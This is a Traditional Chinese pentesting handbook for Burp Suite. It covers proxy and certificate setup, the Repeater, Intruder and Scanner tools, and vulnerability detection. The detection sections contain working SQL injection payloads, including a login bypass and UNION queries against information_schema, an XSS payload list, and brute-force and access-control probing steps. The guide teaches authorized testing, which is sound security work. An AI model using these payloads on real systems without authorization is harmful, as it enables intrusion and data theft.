# Burp Suite 實戰使用手冊

> **版本**: v1.0  
> **最後更新**: 2026-07-26

## 📖 目錄

- [工具簡介](#工具簡介)
- [基本設定](#基本設定)
- [核心功能實戰](#核心功能實戰)
- [常見漏洞檢測](#常見漏洞檢測)
- [進階技巧](#進階技巧)

---

## 工具簡介

**Burp Suite** 是業界標準的 Web 應用安全測試工具，提供攔截、修改、重放 HTTP 請求的完整功能。

### 版本對比

| 功能 | Community (免費) | Professional (付費) |
|------|-----------------|-------------------|
| Proxy 攔截 | ✅ | ✅ |
| Repeater | ✅ | ✅ |
| Intruder (暴力破解) | ⚠️ 限速 | ✅ 全速 |
| Scanner (自動掃描) | ❌ | ✅ |
| Collaborator | ❌ | ✅ |

---

## 基本設定

### 1. 瀏覽器 Proxy 設定

#### 手動設定（適合 Firefox）

```
瀏覽器設定：
- Proxy: 127.0.0.1
- Port: 8080
- 勾選：對所有協定使用此 Proxy
```

#### 使用 FoxyProxy 擴充功能（推薦）

```
1. 安裝 FoxyProxy
2. 新增 Proxy：
   - Title: Burp Suite
   - Proxy IP: 127.0.0.1
   - Port: 8080
3. 一鍵切換 Proxy 開關
```

### 2. SSL/TLS 憑證安裝

```
步驟：
1. 啟動 Burp Suite
2. 瀏覽器訪問：http://burpsuite
3. 下載 CA Certificate
4. 瀏覽器設定 → 憑證 → 匯入
5. 勾選「信任此 CA 來識別網站」
```

### 3. Burp Suite 基本介面

```
┌────────────────────────────────────────────────┐
│ Target │ Proxy │ Intruder │ Repeater │ Scanner │
├────────────────────────────────────────────────┤
│                                                │
│  [Site Map]        [HTTP History]             │
│  example.com       GET /login 200              │
│  ├─ /login         POST /api/user 403          │
│  ├─ /api           GET /search?q=test 200      │
│  └─ /admin                                     │
│                                                │
└────────────────────────────────────────────────┘
```

---

## 核心功能實戰

### 🔍 Proxy（攔截與分析）

#### 基本操作

```
1. Proxy → Intercept → Intercept is on
2. 瀏覽器發送請求
3. Burp 攔截請求
4. 修改請求內容
5. 點擊 Forward 發送
```

#### 實戰範例：修改請求參數

**原始請求**：
```http
POST /login HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

username=test&password=test123
```

**修改後（SQL 注入測試）**：
```http
POST /login HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

username=admin' or 1=1 #&password=anything
```

#### 常用攔截過濾規則

```
Proxy → Options → Intercept Client Requests

範例規則：
1. 只攔截目標域名：
   - Match: Host
   - Condition: example.com

2. 只攔截 POST 請求：
   - Match: Method
   - Condition: POST

3. 排除靜態資源：
   - Match: File extension
   - Condition: ^(jpg|png|css|js)$
   - Action: Don't intercept
```

---

### 🔁 Repeater（手動測試）

#### 基本使用流程

```
1. 在 Proxy → HTTP history 中找到目標請求
2. 右鍵 → Send to Repeater
3. 在 Repeater 標籤修改請求
4. 點擊 Send 查看回應
5. 重複測試不同 Payload
```

#### 實戰範例 1：測試 SQL 注入

```
原始請求：
GET /product?id=5 HTTP/1.1
Host: shop.com

測試 Payload：
id=5'          → 檢查是否報錯
id=5 and 1=1   → 應該正常
id=5 and 1=2   → 應該無結果
id=5 order by 3 -- → 判斷欄位數
id=-1 union select 1,2,3 → UNION 注入
```

#### 實戰範例 2：測試 XSS

```
原始請求：
GET /search?q=test HTTP/1.1

測試 Payload：
q=<script>alert(1)</script>
q=<img src=x onerror=alert(1)>
q=<svg onload=alert(1)>
q=" onmouseover=alert(1) x="
```

#### Repeater 快捷鍵

| 快捷鍵 | 功能 |
|--------|------|
| `Ctrl + R` | 發送到 Repeater |
| `Ctrl + Space` | 發送請求 |
| `Ctrl + U` | URL 編碼選取文字 |
| `Ctrl + Shift + U` | URL 解碼 |
| `Ctrl + B` | Base64 編碼 |
| `Ctrl + Shift + B` | Base64 解碼 |

---

### 💣 Intruder（自動化攻擊）

#### 攻擊類型

| 類型 | 說明 | 使用場景 |
|------|------|----------|
| **Sniper** | 單一位置，逐一測試 | 測試單一參數 |
| **Battering ram** | 多個位置，同一 Payload | 同時測試多個相同參數 |
| **Pitchfork** | 多個位置，對應 Payload | 帳號密碼配對測試 |
| **Cluster bomb** | 多個位置，組合所有 Payload | 全組合暴力破解 |

#### 實戰範例 1：暴力破解登入

```
1. 攔截登入請求：
POST /login HTTP/1.1

username=admin&password=test

2. 發送到 Intruder
3. 設定攻擊位置：
username=admin&password=§payload§

4. 載入密碼字典（Payloads 標籤）：
- Simple list
- 新增常見密碼：admin, 123456, password

5. 設定 Grep - Match：
- Add: "登入成功"
- 或檢查 Response 長度差異

6. Start attack
```

#### 實戰範例 2：目錄爆破

```
1. 攔截任意請求：
GET /admin HTTP/1.1

2. 設定攻擊位置：
GET /§path§ HTTP/1.1

3. 載入目錄字典：
admin
backup
config
uploads
test

4. 設定 Grep - Match：
- Status: 200, 301, 403
- 排除 404

5. 開始攻擊，找出存在的目錄
```

#### 常用 Payload 類型

| Payload 類型 | 說明 | 範例 |
|-------------|------|------|
| Simple list | 簡單列表 | 手動輸入或載入檔案 |
| Runtime file | 從檔案讀取 | 字典檔路徑 |
| Numbers | 數字範圍 | 1-1000, 步進 1 |
| Dates | 日期範圍 | 2020-01-01 to 2024-12-31 |
| Character frobber | 字元變異 | admin → @dmin, adm1n |

---

### 🎯 Scanner（專業版限定）

#### 主動掃描

```
1. Target → Site map
2. 右鍵目標網址
3. Scan → Active scan
4. 選擇掃描範圍
5. 等待掃描完成
6. Dashboard → Issue activity 查看結果
```

#### 被動掃描

```
自動運行，無需手動啟動
掃描所有經過 Proxy 的流量
不發送額外請求，不影響目標
```

---

## 常見漏洞檢測

### SQL 注入檢測

#### 步驟 1：識別注入點

```
在 Repeater 中測試：
GET /product?id=5' HTTP/1.1

觀察回應：
- 資料庫報錯 → 可能有注入
- 頁面異常 → 可能有注入
- 正常顯示 → 可能已過濾
```

#### 步驟 2：判斷注入類型

```
# 整數型注入
id=5 and 1=1  → 正常
id=5 and 1=2  → 無結果

# 字串型注入
id=5' and '1'='1  → 正常
id=5' and '1'='2  → 無結果
```

#### 步驟 3：提取資料

```
# 判斷欄位數
id=5 order by 3 --

# UNION 注入
id=-1 union select 1,database(),version() --

# 列出表名
id=-1 union select 1,table_name,3 from information_schema.tables where table_schema=database() --
```

---

### XSS 檢測

#### 測試 Payload 清單

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe src="javascript:alert(1)">
<body onload=alert(1)>
" onmouseover=alert(1) x="
'><script>alert(String.fromCharCode(88,83,83))</script>
```

#### 檢測位置

```
1. URL 參數：?q=<payload>
2. POST 參數：username=<payload>
3. Cookie：Cookie: user=<payload>
4. Referer：Referer: <payload>
5. User-Agent：User-Agent: <payload>
```

---

### CSRF 檢測

#### 檢測步驟

```
1. 攔截修改資料的請求（如轉帳）
2. 檢查是否有 CSRF Token
3. 嘗試移除 Token 重發
4. 嘗試修改 Token 值
5. 嘗試重放舊 Token

如果移除/修改 Token 仍成功 → 有 CSRF 漏洞
```

#### 生成 CSRF PoC

```
1. 右鍵請求 → Engagement tools → Generate CSRF PoC
2. Burp 自動生成 HTML 表單
3. 儲存為 .html 檔
4. 在另一個瀏覽器測試（已登入目標網站）
```

---

## 進階技巧

### 1. 使用 Match and Replace

```
Proxy → Options → Match and Replace

範例：
- 自動修改 User-Agent
- 自動加入自訂 Header
- 移除 Cookie
- 修改 Referer
```

### 2. Session Handling Rules

```
Project options → Sessions → Session Handling Rules

範例：
- 自動更新 CSRF Token
- 自動登入
- 自動帶入最新 Cookie
```

### 3. 使用 Collaborator（專業版）

```
用途：檢測 SSRF、XXE、DNS Rebinding

範例：
1. Burp menu → Collaborator client
2. Copy to clipboard
3. 在 Payload 中使用該網址
4. 觀察是否有回連
```

### 4. 擴充套件

```
推薦擴充：
- Logger++：增強日誌功能
- Autorize：自動化權限測試
- JSON Beautifier：美化 JSON
- Turbo Intruder：高速暴力破解
- JWT Editor：JWT Token 編輯
```

---

## 實戰案例

### 案例 1：發現隱藏的 API 端點

```
1. Target → Site map
2. 右鍵 → Engagement tools → Discover content
3. Burp 自動爬取並猜測路徑
4. 查看 /api, /v1, /admin 等端點
5. 測試是否有權限控制漏洞
```

### 案例 2：繞過前端驗證

```
1. 攔截提交表單的請求
2. 觀察後端是否重新驗證
3. 修改參數（如金額、權限）
4. Forward 發送
5. 檢查是否成功繞過
```

### 案例 3：測試 API 權限控制

```
情境：發現 API 端點 GET /api/user/123

測試：
1. 正常請求自己的 ID → 200 OK
2. 修改為其他 ID → 是否能存取？
3. 修改 HTTP Method (GET → POST) → 是否有新功能？
4. 測試批量請求 /api/users → 是否洩露所有使用者？
```

---

## 最佳實踐

### ✅ 測試前

- [ ] 取得書面授權
- [ ] 備份 Burp 專案
- [ ] 設定目標範圍（Target → Scope）
- [ ] 關閉無關的功能（降低雜訊）

### ✅ 測試中

- [ ] 記錄所有發現
- [ ] 截圖保存證據
- [ ] 標記重要請求（右鍵 → Highlight）
- [ ] 使用 Burp Collaborator 記錄外部互動

### ✅ 測試後

- [ ] 匯出測試結果
- [ ] 整理漏洞報告
- [ ] 提供修復建議
- [ ] 清除測試資料

---

## 常見問題排解

### Q1: 瀏覽器顯示「不安全的連線」

```
原因：未安裝 Burp CA 憑證
解決：參考「SSL/TLS 憑證安裝」章節
```

### Q2: Intruder 速度很慢

```
原因：Community 版本有速度限制
解決：
1. 升級 Professional 版
2. 使用 Turbo Intruder 擴充
3. 調整 Thread 數量（Options → Resource Pool）
```

### Q3: 無法攔截手機 App 流量

```
解決：
1. 手機 Wi-Fi 設定 Proxy（電腦 IP:8080）
2. 手機安裝 Burp CA 憑證
3. 如仍失敗，可能有 SSL Pinning（需繞過）
```

---

## 📚 參考資源

- [Burp Suite 官方文件](https://portswigger.net/burp/documentation)
- [Burp Suite Academy](https://portswigger.net/web-security)
- [PortSwigger YouTube](https://www.youtube.com/c/PortSwiggerTV)

---

**返回**: [主筆記](../資安維運與漏洞總筆記.md) | [README](../README.md)
